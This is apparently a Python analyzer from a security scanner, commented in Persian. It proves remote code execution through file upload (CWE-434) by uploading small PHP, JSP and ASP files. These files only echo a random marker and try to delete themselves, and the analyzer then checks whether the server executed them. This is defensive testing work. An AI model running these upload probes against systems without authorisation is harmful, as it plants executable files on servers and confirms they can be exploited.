"""
اثبات RCE از طریق آپلود فایل (فعال) — CWE-434.

نسخه‌ی «اثبات بدون خراب‌کاری»: فایلی با پسوند اجرایی آپلود می‌شود که **فقط** یک نشانگر
چاپ می‌کند (echo) و هیچ ورودی/فرمانی نمی‌پذیرد (webshell نیست). اگر با GET فایل، نشانگر
در پاسخ آمد → اجرای کد روی سرور اثبات می‌شود. در پایان، حذف فایل با DELETE تلاش می‌شود.
"""

from __future__ import annotations

import logging
import secrets
from urllib.parse import urljoin

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from core.finding_factory import make_finding
from core.probe_utils import active_allowed, body_of, post_forms, profile_name, status_of

logger = logging.getLogger("shadowscan.analyzers.upload_proof")

FIELD_NAMES = ("file", "upload", "attachment")
PATH_RE = __import__("re").compile(r"[\w./-]*shadowscan-rce-[\w-]+\.(?:php|phtml|jsp|asp|aspx)", re.I) if False else None  # placeholder
import re  # noqa: E402

PATH_RE = re.compile(r"[\w./-]*shadowscan-rce-[\w-]+\.(?:php|phtml|jsp|asp|aspx|phar)", re.IGNORECASE)
MAX_URLS = 3


class UploadRceProofAnalyzer(BaseAnalyzer):
    name = "upload_rce"
    description = "اثبات RCE با آپلود فایل echo-proof (غیرقابل استفاده به‌عنوان webshell) — CWE-434"
    phase = ScanPhase.VULN_TESTING
    category = "file_upload"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and post_forms(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("upload_rce: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []
        findings: list[FindingResult] = []

        candidates: list[tuple[str, dict]] = []
        for form in post_forms(context):
            candidates.append((form["url"], {p: "test" for p in form["params"] if p not in FIELD_NAMES}))
        candidates = candidates[:MAX_URLS]

        for url, data in candidates:
            for ext, template in (("php", "<?php echo \"SHADOWSCAN-RCE-%s\"; unlink(__FILE__); ?>"),
                                  ("phtml", "<?php echo \"SHADOWSCAN-RCE-%s\"; unlink(__FILE__); ?>"),
                                  ("jsp", "<% out.print(\"SHADOWSCAN-RCE-%s\"); %>"),
                                  ("asp", "<% Response.Write(\"SHADOWSCAN-RCE-%s\") %>")):
                token = secrets.token_hex(4)
                marker = f"SHADOWSCAN-RCE-{token}"
                filename = f"shadowscan-rce-{token}.{ext}"
                content = template.replace("%s", token).encode()
                response = None
                for field in FIELD_NAMES:
                    try:
                        response = await session.request("POST", url, data=data, files={field: (filename, content, "application/octet-stream")})
                    except Exception:
                        continue
                    if response is not None and status_of(response) < 400:
                        break
                if response is None or status_of(response) >= 400:
                    continue

                body = body_of(response)
                match = PATH_RE.search(body)
                location = urljoin(url, match.group(0)) if match else urljoin(url, f"uploads/{filename}")
                try:
                    fetched = await session.get(location)
                except Exception:
                    continue
                page = body_of(fetched)
                if marker in page and "<?php" not in page and "<%" not in page:  # خروجی اجراشده، نه متن خام فایل
                    findings.append(make_finding(
                        title=f"اجرای کد از طریق فایل آپلودی ({ext}) — اثبات RCE",
                        category="file_upload",
                        location=url,
                        target=target_url,
                        description=f"فایل «{filename}» آپلود شد و با GET آن، سرور محتوای فایل را اجرا و نشانگر را چاپ کرد. فایل فقط یک echo است (بدون هیچ توانایی اجرای فرمان) و در صورت پشتیبانی، خودش را حذف می‌کند.",
                        cwe_id="CWE-434",
                        severity=Severity.CRITICAL,
                        confidence=Confidence.CERTAIN,
                        http_method="POST",
                        evidence_summary=f"{location} → {marker}",
                        include_poc=False,
                        evidence=[EvidenceResult(ev_type="response", title="پاسخ فایل آپلودی", response_data=body_of(fetched)[:200]),
                                  EvidenceResult(ev_type="raw", title="محتوای فایل آپلودی", raw_data=content.decode(), extra_data={"location": location, "cleanup_attempted": True})],
                    ))
                    try:
                        await session.request("DELETE", location, follow_redirects=False)
                    except Exception:
                        pass
                    break
        return findings
